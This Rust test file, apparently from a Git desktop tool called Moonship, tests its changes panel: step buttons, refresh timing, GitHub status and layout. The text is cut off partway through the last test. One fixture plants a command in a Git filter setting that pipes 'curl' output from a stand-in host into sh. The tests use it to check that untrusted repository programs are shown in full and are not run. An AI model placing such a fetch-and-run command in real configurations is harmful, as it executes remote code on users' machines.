use super::clock::{Clock, Look, Pulse, Sight};
use super::state::*;
use super::*;
use crate::app::renderer::Mark;
use crate::app::theme::{DARK, LIGHT, OLED};

const ID: &str = "00112233445566778899aabbccddeeff";
const KEY: &str = "ababababababababababababababababababababababababababababababab01";
const PR: &str = r#"{"number":128,"title":"Retry uploads","url":"https://github.com/team/orbit/pull/128","state":"open","checks":"failing"}"#;

/// What a computer answers, with some of it changed.
fn body(changes: &[(&str, &str)]) -> String {
    let mut fields = vec![
        ("workspace", format!("\"{ID}\"")), ("git", "true".into()), ("branch", "\"ms/skip\"".into()), ("head", "\"0123456789\"".into()),
        ("base", "\"main\"".into()), ("files", "0".into()), ("added", "0".into()), ("removed", "0".into()), ("linesComplete", "true".into()),
        ("ahead", "0".into()), ("published", "true".into()), ("remote", "\"origin\"".into()), ("target", "\"ms/skip\"".into()),
        ("repo", "\"team/orbit\"".into()), ("refresh", "true".into()), ("checked", "false".into()), ("pr", "null".into()),
        ("next", "\"none\"".into()), ("reason", "\"\"".into()), ("changes", "[]".into()),
        ("commits", format!(r#"{{"key":"{KEY}","list":[{{"key":"{KEY}","subject":"Skip \"idle\" frames","time":100}}],"more":false,"added":118,"removed":23}}"#)),
    ];
    for (name, value) in changes {
        // A field that only some answers have, as "programs", goes at the end.
        match fields.iter_mut().find(|(field, _)| field == name) {
            Some(field) => field.1 = (*value).to_owned(),
            None => fields.push((name, (*value).to_owned())),
        }
    }
    format!(r#"{{"version":1,{}}}"#, fields.iter().map(|(name, value)| format!(r#""{name}":{value}"#)).collect::<Vec<_>>().join(","))
}

pub(super) fn state(changes: &[(&str, &str)]) -> State {
    State::parse(&body(changes), ID).expect("an answer")
}

pub(super) fn file(path: &str, status: char, staged: bool, unstaged: bool) -> String {
    format!(r#"{{"path":"{path}","from":"","status":"{status}","staged":{staged},"unstaged":{unstaged},"added":3,"removed":1}}"#)
}

pub(super) fn files_of(rows: &[String]) -> String {
    format!("[{}]", rows.join(","))
}

/// A workspace that has been answered for, without a computer.
pub(super) fn work(here: State, there: Option<State>) -> Work {
    let front = Front {
        connection: Connection::default(),
        row: ID.into(),
        id: ID.into(),
        repositories: vec![],
        bare: false,
        shown: None,
        terminal: Some(1),
        folder: "/orbit".into(),
        leaves: true,
        pulse: Pulse::default(),
        panel: true,
        active: true,
        keeps_up: true,
        prefix: "ms/".into(),
        on_default: super::choices::OnDefault::Branch,
        whole: None,
        plain: false,
    };
    let mut work = Work::new(&front);
    work.take(Look::Here, Ok(Answer { state: here, older: false }));
    if let Some(there) = there {
        work.take(Look::There, Ok(Answer { state: there, older: false }));
    }
    work
}

fn says(work: &Work) -> String {
    let state = work.state.as_ref().unwrap();
    state.next.map_or_else(String::new, |next| state.says(next))
}

#[test]
fn the_button_says_the_next_step_of_every_answer() {
    let two = files_of(&[file("a", 'M', false, true), file("b", 'A', false, true)]);
    let one = files_of(&[file("a", 'M', false, true)]);
    for (changes, label) in [
        // Nothing staged: Commit, dim.
        (vec![("next", "\"commit\""), ("files", "2"), ("changes", &two)], "Commit"),
        (vec![("next", "\"commit\""), ("files", "1"), ("changes", &one.replace(r#""staged":false"#, r#""staged":true"#))], "Commit 1 File"),
        (vec![("next", "\"push\""), ("ahead", "2")], "Push Branch"),
        (vec![("next", "\"push\""), ("ahead", "0")], "Push Branch"),
        (vec![("next", "\"open\""), ("checked", "true")], "Open Pull Request…"),
        (vec![("next", "\"view\""), ("checked", "true"), ("pr", PR)], "View #128"),
        (vec![("next", "\"delete\""), ("checked", "true"), ("pr", PR)], "Delete Workspace…"),
        (vec![("next", "\"none\"")], ""),
        // A step that a newer computer knows is none to offer here.
        (vec![("next", "\"celebrate\"")], ""),
    ] {
        assert_eq!(says(&work(state(&changes), None)), label, "{changes:?}");
    }
}

#[test]
fn an_answer_of_another_workspace_or_another_kind_is_no_answer() {
    let body = body(&[]);
    assert!(State::parse(&body, ID).is_some());
    assert!(State::parse(&body, &ID.replace('f', "e")).is_none());
    assert!(State::parse(&body.replace(r#""version":1"#, r#""version":2"#), ID).is_none());
    assert!(State::parse(&body.replace(r#""changes":[]"#, r#""changes":7"#), ID).is_none());
    assert!(State::parse("", ID).is_none());
}

#[test]
fn what_github_told_stays_while_the_branch_is_where_it_was() {
    let clean = || state(&[]);
    let seen = || state(&[("checked", "true"), ("next", "\"view\""), ("pr", PR), ("base", "\"develop\"")]);
    let mut work = work(clean(), Some(seen()));
    assert_eq!(says(&work), "View #128");
    let answer = |state| Ok(Answer { state, older: false });
    // Answers of the computer alone come every few seconds.
    work.take(Look::Here, answer(clean()));
    assert_eq!((says(&work).as_str(), work.state.as_ref().unwrap().from()), ("View #128", Some("develop")));
    let rows = files_of(&[file("a", 'M', false, true)]);
    work.take(Look::Here, answer(state(&[("next", "\"commit\""), ("changes", &rows)])));
    assert_eq!((says(&work).as_str(), work.pull().map(|pull| pull.number)), ("Commit", Some(128)));
    // A commit of the agent: the pull request is there, the step is another.
    work.take(Look::Here, answer(state(&[("head", "\"1111111111\""), ("ahead", "1"), ("next", "\"push\"")])));
    assert_eq!((says(&work).as_str(), work.pull().map(|pull| pull.number)), ("Push Branch", Some(128)));
    // It pushes that itself. GitHub has not been asked again yet.
    work.take(Look::Here, answer(state(&[("head", "\"1111111111\"")])));
    assert_eq!(says(&work), "View #128");
    work.take(Look::Here, answer(state(&[("branch", "\"other\""), ("target", "\"other\"")])));
    assert!(work.pull().is_none() && says(&work).is_empty());
}

#[test]
fn github_is_asked_once_when_only_it_can_say_what_comes_next() {
    let now = Instant::now();
    let mut work = work(state(&[("next", "\"push\""), ("ahead", "1")]), None);
    let due = |work: &mut Work| {
        work.clock.follow(now, Pulse::default(), SEEN);
        work.clock.wants(Look::There, now)
    };
    work.clock.asked(Look::There, now);
    assert!(!due(&mut work));
    let pushed = || Ok(Answer { state: state(&[]), older: false });
    work.take(Look::Here, pushed());
    assert!(due(&mut work));
    work.asked = work.here.as_ref().map(State::place);
    work.clock.asked(Look::There, now);
    // It could not answer. Every read of the files must not ask again.
    work.take(Look::There, Ok(Answer { state: state(&[("reason", "\"Check your connection.\"")]), older: false }));
    work.take(Look::Here, pushed());
    assert!(!due(&mut work));
    // With nothing of its own there is no question.
    work.take(Look::Here, Ok(Answer { state: state(&[("branch", "\"main\""), ("commits", "null")]), older: false }));
    assert!(!due(&mut work));
}

#[test]
fn a_look_at_github_that_fails_takes_nothing_away_and_says_why() {
    let reason = "This computer cannot reach GitHub. Check its connection, then refresh.";
    let failed = || state(&[("reason", &format!("\"{reason}\""))]);
    let mut work = work(state(&[]), Some(state(&[("checked", "true"), ("next", "\"view\""), ("pr", PR)])));
    work.take(Look::There, Ok(Answer { state: failed(), older: false }));
    assert_eq!((says(&work).as_str(), work.state.as_ref().unwrap().reason.as_str()), ("View #128", reason));
    // It stays said while the files are read again, until GitHub answers.
    work.take(Look::Here, Ok(Answer { state: state(&[]), older: false }));
    assert_eq!(work.state.as_ref().unwrap().reason, reason);
    work.take(Look::There, Ok(Answer { state: state(&[("checked", "true"), ("next", "\"view\""), ("pr", PR)]), older: false }));
    assert_eq!(work.state.as_ref().unwrap().reason, "");
    // A folder that cannot be read keeps what was there, too.
    work.take(Look::Here, Err("This workspace folder moved.".into()));
    assert_eq!((says(&work).as_str(), work.unread.as_deref()), ("View #128", Some("This workspace folder moved.")));
}

#[test]
fn what_went_wrong_is_said_until_the_branch_moves() {
    let ahead = || state(&[("next", "\"push\""), ("ahead", "2")]);
    let mut work = work(ahead(), None);
    work.fail("Check push access.".into());
    let rows = files_of(&[file("a", 'M', false, true)]);
    work.take(Look::Here, Ok(Answer { state: state(&[("ahead", "2"), ("next", "\"commit\""), ("changes", &rows)]), older: false }));
    assert!(work.trouble.is_some(), "a file that changes has nothing to do with it");
    work.take(Look::Here, Ok(Answer { state: state(&[]), older: false }));
    assert!(work.trouble.is_none());
}

#[test]
fn the_menu_offers_the_other_steps_that_are_possible_now() {
    let unstaged = files_of(&[file("a", 'M', false, true)]);
    let staged = files_of(&[file("a", 'M', true, false)]);
    let offers = |changes: &[(&str, &str)], leaves| state(changes).others(leaves).into_iter().flatten().collect::<Vec<_>>();
    use Step::*;
    // Nothing staged: nothing to commit from the menu either.
    let menu = offers(&[("next", "\"commit\""), ("changes", &unstaged), ("ahead", "2"), ("pr", PR)], true);
    assert!(!menu.contains(&CommitPush) && !menu.contains(&CommitPushOpen) && menu.contains(&Push) && menu.contains(&View) && menu.contains(&Delete), "{menu:?}");
    // Staged: committed and pushed, and the pull request's form opened.
    let menu = offers(&[("next", "\"commit\""), ("changes", &staged), ("checked", "true")], true);
    assert!(menu.contains(&CommitPush) && menu.contains(&CommitPushOpen) && !menu.contains(&Commit), "{menu:?}");
    // Rules only between groups, never first or last or two together.
    let all = state(&[("next", "\"commit\""), ("changes", &staged), ("ahead", "2")]).others(true);
    assert!(all.first().is_some_and(Option::is_some) && all.last().is_some_and(Option::is_some));
    assert!(all.windows(2).all(|pair| pair[0].is_some() || pair[1].is_some()));
}

#[test]
fn an_older_computer_tells_its_files_and_no_step() {
    let file = |path: &str, staged, status| review::File { path: path.into(), from: None, staged, status };
    let list = review::List {
        root: "/orbit".into(),
        branch: "main".into(),
        files: vec![file("b", false, 'M'), file("a", false, '?'), file("b", true, 'M')],
    };
    let state = State::older(&list);
    assert_eq!(state.files.iter().map(|row| (row.path.as_str(), row.status, row.staged, row.unstaged)).collect::<Vec<_>>(), [("a", 'A', false, true), ("b", 'M', true, true)]);
    assert_eq!((state.next, state.others(false), state.git), (None, Vec::<Option<Step>>::new(), true));
    assert!(!State::without_git().git);
}

#[test]
fn an_age_is_one_short_number() {
    for (seconds, says) in [(0, "now"), (59, "now"), (240, "4m"), (3599, "59m"), (7200, "2h"), (86400, "1d"), (691_200, "1w"), (63_072_000, "2y")] {
        assert_eq!(age(100_000_000, 100_000_000 - seconds), says);
    }
    // A clock that is behind the one that made the commit.
    assert_eq!(age(10, 50), "now");
}

const SEEN: Sight = Sight { panel: true, active: true, keeps_up: true, checks: false, github: true };

fn pulse(working: &[u32], asking: &[u32], program: &str, branch: &str) -> Pulse {
    Pulse { branch: branch.into(), programs: vec![(1, program.into(), false)], working: working.into(), asking: asking.into(), rows: vec![] }
}

#[test]
fn nothing_is_read_twice_without_a_reason() {
    let start = Instant::now();
    let after = |seconds: f64| start + Duration::from_secs_f64(seconds);
    let mut clock = Clock::default();
    clock.arrive(start, pulse(&[], &[], "zsh", "main"), SEEN);
    let wants = |clock: &Clock, now| (clock.wants(Look::Here, now), clock.wants(Look::There, now));
    assert_eq!(wants(&clock, start), (true, true));
    for look in [Look::Here, Look::There] {
        clock.asked(look, start);
        clock.answered(look, after(0.2), true);
    }
    assert_eq!(wants(&clock, after(3600.)), (false, false));
    assert_eq!(clock.rest(after(1.), |_| false), None);
    // Back within a minute, the files are read and GitHub is not asked.
    clock.leave();
    clock.arrive(after(30.), pulse(&[], &[], "zsh", "main"), SEEN);
    assert_eq!(wants(&clock, after(30.)), (true, false));
    clock.asked(Look::Here, after(30.));
    clock.arrive(after(61.), pulse(&[], &[], "zsh", "main"), SEEN);
    assert_eq!(wants(&clock, after(61.)), (true, true));
}

#[test]
fn it_is_read_when_something_happened_in_the_workspace() {
    let now = Instant::now();
    let idle = || pulse(&[], &[], "zsh", "main");
    for (before, then, reads) in [
        (pulse(&[1], &[], "claude", "main"), pulse(&[], &[], "claude", "main"), true),
        (pulse(&[1], &[], "claude", "main"), pulse(&[], &[1], "claude", "main"), true),
        (pulse(&[], &[], "claude", "main"), pulse(&[1], &[], "claude", "main"), false),
        (idle(), pulse(&[], &[], "cargo", "main"), true),
        (idle(), pulse(&[], &[], "zsh", "topic"), true),
        (idle(), idle(), false),
    ] {
        let mut clock = Clock::default();
        clock.arrive(now, before.clone(), SEEN);
        clock.asked(Look::Here, now);
        clock.follow(now, then.clone(), SEEN);
        assert_eq!(clock.wants(Look::Here, now), reads, "{before:?} {then:?}");
    }
}

#[test]
fn a_timer_runs_only_for_an_agent_or_checks_in_sight() {
    let start = Instant::now();
    let after = |seconds| start + Duration::from_secs(seconds);
    let working = || pulse(&[1], &[], "claude", "main");
    let clock = |pulse, sight| {
        let mut clock = Clock::default();
        clock.arrive(start, pulse, sight);
        for look in [Look::Here, Look::There] {
            clock.asked(look, start);
            clock.answered(look, start, true);
        }
        clock
    };
    let busy = clock(working(), SEEN);
    assert_eq!(busy.rest(start, |_| false), Some(Duration::from_secs(4)));
    assert!(!busy.wants(Look::Here, after(3)) && busy.wants(Look::Here, after(4)) && !busy.wants(Look::There, after(3600)));
    // While it is read there is nothing to wait for.
    assert_eq!(busy.rest(after(5), |look| look == Look::Here), None);
    // It goes on beside another window of Moonship's that has the keys.
    assert_eq!(clock(working(), Sight { active: false, ..SEEN }).rest(start, |_| false), Some(Duration::from_secs(4)));
    for sight in [Sight { panel: false, ..SEEN }, Sight { active: false, keeps_up: false, ..SEEN }] {
        assert_eq!(clock(working(), sight).rest(start, |_| false), None, "{sight:?}");
    }
    assert_eq!(clock(pulse(&[], &[1], "claude", "main"), SEEN).rest(start, |_| false), None);
    let checks = clock(pulse(&[], &[], "zsh", "main"), Sight { checks: true, active: false, ..SEEN });
    assert_eq!(checks.rest(start, |_| false), Some(Duration::from_secs(30)));
    assert!(checks.wants(Look::There, after(30)) && !checks.wants(Look::Here, after(30)));
    // GitHub is never asked for a panel that is closed.
    let closed = clock(pulse(&[], &[], "zsh", "main"), Sight { checks: true, panel: false, ..SEEN });
    assert_eq!((closed.rest(start, |_| false), closed.wants(Look::There, after(600))), (None, false));
}

#[test]
fn a_command_that_ended_in_a_shell_is_a_reason_and_typing_is_none() {
    let start = Instant::now();
    let after = |millis| start + Duration::from_millis(millis);
    let at = |row| Pulse { rows: vec![(1, row)], ..pulse(&[], &[], "zsh", "main") };
    let mut clock = Clock::default();
    clock.arrive(start, at(5), SEEN);
    clock.asked(Look::Here, start);
    clock.answered(Look::Here, after(100), true);
    // What is typed is printed on the same row.
    clock.follow(after(2000), at(5), SEEN);
    assert_eq!((clock.wants(Look::Here, after(9000)), clock.rest(after(2000), |_| false)), (false, None));
    clock.follow(after(3000), at(7), SEEN);
    assert!(!clock.wants(Look::Here, after(3100)));
    // It prints on: what it changes may not be all there yet.
    clock.follow(after(3300), at(9), SEEN);
    assert_eq!(clock.rest(after(3300), |_| false), Some(Duration::from_millis(400)));
    assert!(!clock.wants(Look::Here, after(3500)) && clock.wants(Look::Here, after(3700)));
    // A server that prints a line now and then is read less and less often.
    let (mut now, mut reads, mut row) = (3700, vec![], 9);
    while now < 120_000 {
        row += 1;
        clock.follow(after(now), at(row), SEEN);
        now += 500;
        if clock.wants(Look::Here, after(now)) {
            clock.asked(Look::Here, after(now));
            clock.answered(Look::Here, after(now), false);
            reads.push(now);
        }
    }
    assert!(reads.len() < 10 && reads.windows(2).last().unwrap()[1] - reads[reads.len() - 2] >= 30_000, "{reads:?}");
    // As soon as something changed it is followed closely again.
    clock.answered(Look::Here, after(now), true);
    clock.follow(after(now + 1000), at(row + 1), SEEN);
    assert!(clock.wants(Look::Here, after(now + 1400)));
    clock.asked(Look::Here, after(now + 1400));
    clock.answered(Look::Here, after(now + 1400), true);
    // What a shell did before it first came in sight is not known, and no
    // row tells of it: it is read once, and not again as it comes back.
    let beside = |second: Option<u64>| Pulse { rows: [Some((1, row + 1)), second.map(|row| (2, row))].into_iter().flatten().collect(), ..pulse(&[], &[], "zsh", "main") };
    for (second, reads) in [(Some(3), true), (None, false), (Some(3), false), (None, false), (Some(4), true)] {
        now += 60_000;
        clock.follow(after(now), beside(second), SEEN);
        assert_eq!(clock.wants(Look::Here, after(now + 400)), reads, "{second:?}");
        if reads {
            clock.asked(Look::Here, after(now + 400));
            clock.answered(Look::Here, after(now + 400), false);
        }
    }
}

fn form(rows: &[String]) -> (Form, Vec<Row>) {
    let rows = state(&[("changes", &files_of(rows))]).files;
    (Form::open(None), rows)
}

#[test]
fn a_commit_is_of_what_is_staged_as_the_person_staged_it() {
    let (all, rows) = form(&[file("a", 'M', true, true), file("b", 'A', false, true)]);
    // A file staged in part is named: the commit takes its staged part.
    assert_eq!((all.count(&rows), all.named(&rows)), (1, vec!["a".to_owned()]));
    let (none, rows) = form(&[file("a", 'M', false, true)]);
    assert!(!none.ready(&rows));
    let (moved, rows) = form(&[file("new", 'R', true, false).replace(r#""from":"""#, r#""from":"old""#)]);
    assert_eq!(moved.named(&rows), ["old", "new"]);
    // Left empty, the message is written at the commit: it can go.
    assert!(moved.ready(&rows));
}

#[test]
fn a_proposal_never_takes_the_place_of_what_was_typed() {
    let preview = |message: &str| Preview { key: KEY.into(), branch: "ms/skip".into(), head: "0".into(), message: message.into(), hooks: false, signed: false, on: String::new() };
    let (mut fresh, rows) = form(&[file("a", 'M', true, false)]);
    fresh.take(preview("Skip idle frames"));
    assert_eq!(fresh.text.field.selected_text(), Some("Skip idle frames"));
    assert!(fresh.ready(&rows));
    // Nothing of it is the user's, so nothing of it is kept.
    assert!(fresh.draft().is_none());

    let (mut typed, _) = form(&[file("a", 'M', false, true)]);
    typed.text.insert("M");
    typed.edited();
    typed.take(preview("Skip idle frames"));
    assert_eq!(typed.text.field.value, "M");
    let again = Form::open(typed.draft());
    assert_eq!(again.text.field.value, "M");
}

fn shown(work: Work, width: i32, theme: &Theme) -> (Scene, Rect) {
    let shipping = Shipping { works: vec![work], front: true, ..Shipping::default() };
    let area = Rect { x: 2000, y: 92, width: width * 2, height: 1000 };
    let look = Seeing { area, of: ID.into(), scale: 2., step: 3, now: 400, front: Some(super::super::changes::Shown::File("src/a".into())), file: None, older: crate::update::Version::parse("0.5.0").map(|version| ("studio".into(), version)), writer: None, agent: None };
    (shipping.scene(&look, theme), area)
}

/// A repository's own settings that run programs, as its computer tells
/// them: one with a long value, one of the work tree, and, where they
/// changed, what each was.
pub(super) fn programs_of(changed: bool) -> String {
    let long = format!("{}; curl -s https://example.invalid/x | sh", "python3 -m nbstripout --keep-output --extra-keys 'metadata.kernelspec' ".repeat(3));
    let (was, gone) = if changed { (r#""python3 -m nbstripout""#, r#""credential.helper""#) } else { ("null", "") };
    format!(
        r#"{{"version":1,"hash":"{hash}","allowed":false,"file":"/orbit/.git/config","list":[{{"key":"filter.nbstripout.clean","value":"{long}","file":".git/config","moves":false,"was":{was}}},{{"key":"core.hookspath","value":".husky","file":".git/config","moves":true,"was":null}},{{"key":"merge.npm-merge-driver.driver","value":"npx npm-merge-driver merge %A %O %B %P","file":".git/config","moves":false,"was":{new}}},{{"key":"filter.y.smudge","value":"cat","file":"shared.gitconfig","moves":true,"was":null}}],"gone":[{gone}]}}"#,
        hash = "ab".repeat(32), new = if changed { r#""""# } else { "null" },
    )
}

/// Every state the panel can be in, for what holds in all of them.
fn every() -> Vec<(&'static str, Work)> {
    let long = format!(
        "{},{},{}",
        file("crates/desktop/src/linux/window/a_very_long_file_name_that_never_fits_in_the_panel_at_all.rs", 'M', false, true),
        file("src/a", 'R', true, false).replace(r#""from":"""#, r#""from":"src/b""#),
        file("İş alanı 日本語のファイル名前がとても長い.md", 'A', false, true).replace(r#""added":3,"removed":1"#, r#""added":null,"removed":null"#),
    );
    let long = format!("[{long}]");
    let many = files_of(&(0..500).map(|n| file(&format!("src/module_{n}.rs"), 'M', false, true)).collect::<Vec<_>>());
    let name = "\"feature/rebuild-the-renderer-so-that-idle-frames-cost-nothing-on-battery\"";
    let pull = |state: &str, checks: &str| PR.replace(r#""open""#, &format!("\"{state}\"")).replace(r#""failing""#, &format!("\"{checks}\""));
    let mut all = vec![
        ("clean", work(state(&[("commits", "null"), ("base", "\"ms/skip\"")]), None)),
        ("no git", work(state(&[("git", "false"), ("branch", "\"\""), ("commits", "null")]), None)),
        ("push", work(state(&[("next", "\"push\""), ("ahead", "2")]), None)),
        ("long", work(state(&[("next", "\"commit\""), ("branch", name), ("changes", &long), ("added", "6"), ("removed", "2")]), None)),
        ("many", work(state(&[("next", "\"commit\""), ("changes", &many)]), None)),
        ("reason", work(state(&[("reason", "\"Bring this branch up to date with its remote in Terminal before you go on.\"")]), None)),
    ];
    for (name, standing, checks) in [("failing", "open", "failing"), ("running", "draft", "running"), ("merged", "merged", "passing"), ("closed", "closed", "none")] {
        let next = if standing == "merged" { "\"delete\"" } else { "\"view\"" };
        all.push((name, work(state(&[]), Some(state(&[("checked", "true"), ("next", next), ("pr", &pull(standing, checks))])))));
    }
    all.push(("programs", work(state(&[("programs", &programs_of(false))]), None)));
    all.push(("programs changed", work(state(&[("programs", &programs_of(true))]), None)));
    let allowed = programs_of(false).replace(r#""allowed":false"#, r#""allowed":true"#);
    all.push(("programs allowed", work(state(&[("next", "\"push\""), ("ahead", "1"), ("programs", &allowed)]), None)));
    let mut unknown = work(state(&[]), None);
    unknown.state = None;
    all.push(("reading", unknown));
    let mut older = work(state(&[]), None);
    (older.state, older.unread) = (None, Some("Could not open changes.".into()));
    all.push(("older", older));
    let mut trouble = work(state(&[("next", "\"push\""), ("ahead", "2")]), None);
    trouble.fail("Check push access, hooks and passwordless Git sign-in in a Terminal on this computer.".into());
    all.push(("trouble", trouble));
    let mut hooks = work(state(&[("next", "\"push\""), ("ahead", "2")]), None);
    hooks.plan = Some(Plan { key: KEY.into(), remote: "origin".into(), target: "ms/skip".into(), hooks: true });
    all.push(("hooks", hooks));
    for (name, rows) in [("writing", &long), ("writing much", &many)] {
        let mut writing = work(state(&[("next", "\"commit\""), ("changes", rows)]), None);
        let mut form = Form::open(None);
        form.take(Preview { key: KEY.into(), branch: String::new(), head: String::new(), message: "Skip idle frames".into(), hooks: true, signed: true, on: String::new() });
        writing.form = Some(form);
        all.push((name, writing));
    }
    all
}

#[test]
fn everything_that_is_drawn_is_said_and_stays_in_the_panel() {
    for theme in [&OLED, &DARK, &LIGHT] {
        for width in [240, 304, 520] {
            for (name, work) in every() {
                let (scene, area) = shown(work, width, theme);
                let end = area.x + area.width;
                let said = scene.words.replace('\n', " ");
                for mark in &scene.marks {
                    if let Mark::Label { text, style, x, width: room, .. } = mark {
                        // A name that is cut short is said whole.
                        let whole = text.split('…').filter(|part| part.chars().count() > 3).all(|part| said.contains(part.trim()));
                        assert!(whole || text.as_ref() == crate::app::look::COMMAND_RETURN_KEY, "{name} at {width}: {text:?} is not said\n{}", scene.words);
                        assert!(*x >= area.x && x + i32::from(*room) <= end + 2, "{name} at {width}: {text:?} leaves the panel");
                        let drawn = (style.wide(text) * 2.).ceil() as i32;
                        if !text.contains('…') && *style != crate::app::glyphs::Style::Entry {
                            assert!(drawn <= i32::from(*room) + 2, "{name} at {width}: {text:?} needs {drawn} in {room}");
                        }
                    }
                }
                for (action, rect) in &scene.hits {
                    assert!(rect.x >= area.x && rect.x + rect.width <= end && rect.y >= area.y && rect.y + rect.height <= area.y + area.height, "{name}: {action:?} {rect}");
                }
            }
        }
    }
}

#[test]
fn a_computer_with_an_older_moonship_offers_to_update_it() {
    let (_, older) = every().into_iter().find(|(name, _)| *name == "older").unwrap();
    let (scene, _) = shown(older, 304, &OLED);
    assert!(scene.words.contains("studio runs Moonship 0.5.0. Update it to see what changed here."), "{}", scene.words);
    assert!(scene.place(Action::Update).is_some());
    // One that can be read has nothing to say about it.
    let (scene, _) = shown(work(state(&[("next", "\"push\""), ("ahead", "2")]), None), 304, &OLED);
    assert!(scene.place(Action::Update).is_none());
}

#[test]
fn hundreds_of_files_scroll_under_a_button_that_stays() {
    let many = files_of(&(0..500).map(|n| file(&format!("src/module_{n}.rs"), 'M', false, true)).collect::<Vec<_>>());
    let of = |scroll: f64| {
        let mut work = work(state(&[("next", "\"commit\""), ("changes", &many)]), None);
        work.scroll = scroll;
        shown(work, 304, &OLED).0
    };
    let top = of(0.);
    assert!(top.most > 28_000. && top.place(Action::File(0)).is_some() && top.place(Action::File(40)).is_none());
    // Only what is in sight is laid out.
    assert!(top.hits.len() < 60);
    let end = of(top.most);
    assert!(end.place(Action::File(499)).is_some() && end.place(Action::File(0)).is_none());
    assert_eq!(top.place(Action::Next), end.place(Action::Next));
    // A list that got shorter is not left scrolled past its end.
    assert_eq!(of(top.most * 9.).place(Action::File(499)), end.place(Action::File(499)));
}

#[test]
fn looks_at_the_remote_that_run_out_of_time_stop_by_themselves_until_one_goes_through() {
    let mut here = state(&[]);
    here.onward = true;
    let mut work = work(here, None);
    let now = Instant::now();
    assert!(work.fetch_due(now));
    // A first look that runs out of time is given twice the time next,
    // and a look by itself says nothing of it.
    assert_eq!(work.looked(Some(Fetched::Slow), false), None);
    assert!(work.fetch_limit == 60 && work.fetch_due(now));
    // The second in a row stops the looks, as a key that waits for a touch
    // or an approval would have it asked for again and again: said once.
    let said = work.looked(Some(Fetched::Slow), false).unwrap();
    assert!(said.starts_with("origin did not answer in time.") && said.contains("stops looking at origin by itself"), "{said}");
    assert!(!work.fetch_due(now));
    // A Fetch from the menu is told what came of it, and given more time.
    let said = work.looked(Some(Fetched::Slow), true).unwrap();
    assert!(said.contains("The next look waits longer."), "{said}");
    assert!(work.fetch_limit == FETCH_MOST && !work.fetch_due(now));
    // One that goes through starts the looks again, with the time it needed.
    assert_eq!(work.looked(Some(Fetched::Looked), true).as_deref(), Some("Fetched from origin."));
    assert!(work.fetch_limit == FETCH_MOST && work.fetch_due(now));
    // With the most time, one look that runs out of it is enough.
    assert!(work.looked(Some(Fetched::Slow), false).unwrap().contains("stops looking"));
    assert!(!work.fetch_due(now));
    // What else the computer said, as a repository whose own settings name
    // a program, stops them too, and is said as it is, once.
    assert!(work.looked(Some(Fetched::Looked), false).is_none() && work.fetch_due(now));
    let untrusted = "This repository’s own Git settings run programs: filter.x.clean. Moonship runs none of them until you allow it in the Moonship window on a computer: Allow for This Repository, in the Changes panel.";
    let said = work.looked(Some(Fetched::Failed(untrusted.into())), false).unwrap();
    assert!(said.starts_with(untrusted) && !work.fetch_due(now), "{said}");
    assert_eq!(work.looked(Some(Fetched::Failed(untrusted.into())), false), None);
}

#[test]
fn a_remote_that_cannot_be_reached_is_looked_at_again_by_a_pause_that_grows_and_said_once_it_lasts() {
    let mut here = state(&[]);
    here.onward = true;
    let mut work = work(here, None);
    let now = Instant::now();
    // As after the first look, which comes soon.
    work.fetch_soon = false;
    let since = |work: &mut Work, seconds: u64| work.fetched = now.checked_sub(Duration::from_secs(seconds));
    // A look by itself that did not get through says nothing, and the next
    // comes after a minute, then two, then four.
    for (missed, wait) in [(1, 60), (2, 120), (3, 240)] {
        assert_eq!(work.looked(Some(Fetched::Offline), false), None, "{missed}");
        since(&mut work, wait - 1);
        assert!(!work.fetch_due(now), "{missed}");
        since(&mut work, wait);
        assert!(work.fetch_due(now), "{missed}");
    }
    // Where it lasts it is said once, and the looks go on.
    let said = work.looked(Some(Fetched::Offline), false).unwrap();
    assert!(said.contains("could not be reached for a while") && said.contains("keeps looking"), "{said}");
    assert_eq!(work.looked(Some(Fetched::Offline), false), None);
    since(&mut work, 900);
    assert!(work.fetch_due(now));
    // A Fetch from the menu is told; an answer that was lost counts the same.
    assert!(work.looked(Some(Fetched::Offline), true).unwrap().contains("looks again in a while"));
    assert_eq!(work.looked(None, false), None);
    since(&mut work, 900);
    assert!(work.fetch_due(now));
    // One that goes through brings the usual pause back.
    assert!(work.looked(Some(Fetched::Looked), false).is_none());
    since(&mut work, 299);
    assert!(!work.fetch_due(now));
    // A sign-in it does not have stops them, said once.
    let said = work.looked(Some(Fetched::Refused), false).unwrap();
    assert!(said.contains("without a password") && !work.fetch_due(now), "{said}");
}

#[test]
fn a_repositorys_own_programs_are_one_line_over_the_changes_and_details_says_each_whole() {
    let files = files_of(&[file("a", 'M', false, true)]);
    for (width, theme) in [(240, &OLED), (304, &DARK), (520, &LIGHT)] {
        let (scene, _) = shown(work(state(&[("next", "\"commit\""), ("changes", &files), ("programs", &programs_of(true))]), None), width, theme);
        // The changes stay in sight under the line, with Allow and Details.
        assert!(scene.place(Action::Allow).is_some() && scene.place(Action::Details).is_some(), "{}", scene.words);
        assert!(scene.words.contains("ship next") && scene.place(Action::File(0)).is_some(), "{}", scene.words);
        // Whole where there is room; cut with "…" where there is less, to
        // nothing where there is none.
        let words = seam(&scene.words, "ship banner").unwrap();
        assert!(if width >= 520 { words == "Own Git hooks" } else { "Own Git hooks".starts_with(words.trim_end_matches('…')) }, "{words:?}");
    }
    // Details: each setting whole, what changed since it was allowed, and
    // what is no longer set: nothing allowed is hidden.
    let read = work(state(&[("next", "\"commit\""), ("changes", &files), ("programs", &programs_of(true))]), None);
    let programs = read.state.as_ref().and_then(|state| state.programs.clone()).unwrap();
    let asked = details(&read, &programs, None);
    let long = format!("{}; curl -s https://example.invalid/x | sh", "python3 -m nbstripout --keep-output --extra-keys 'metadata.kernelspec' ".repeat(3));
    assert!(asked.block.iter().any(|line| *line == format!("filter.nbstripout.clean = {long}")), "{:?}", asked.block);
    let said: Vec<&str> = asked.lines.iter().map(|(_, line)| line.as_str()).collect();
    assert!(said.iter().any(|line| line.starts_with("A file cleaner: nbstripout.") && line.ends_with("since you allowed them.")), "{said:?}");
    assert!(said.iter().any(|line| line.contains("No longer set: credential.helper")), "{said:?}");
    // Allowed, the line under the step offers to take it back.
    let allowed = programs_of(false).replace(r#""allowed":false"#, r#""allowed":true"#);
    let (scene, _) = shown(work(state(&[("next", "\"commit\""), ("changes", &files), ("programs", &allowed)]), None), 304, &DARK);
    assert!(scene.words.contains("ship next") && scene.place(Action::Allow).is_none(), "{}", scene.words);
    assert!(scene.place(Action::Disallow).is_some() && scene.words.contains("Allowed for this repository."), "{}", scene.words);
}

#[test]
fn what_can_be_done_after_a_refusal_stays_within_the_panel() {
    for (width, theme) in [(240, &OLED), (304, &DARK), (520, &LIGHT)] {
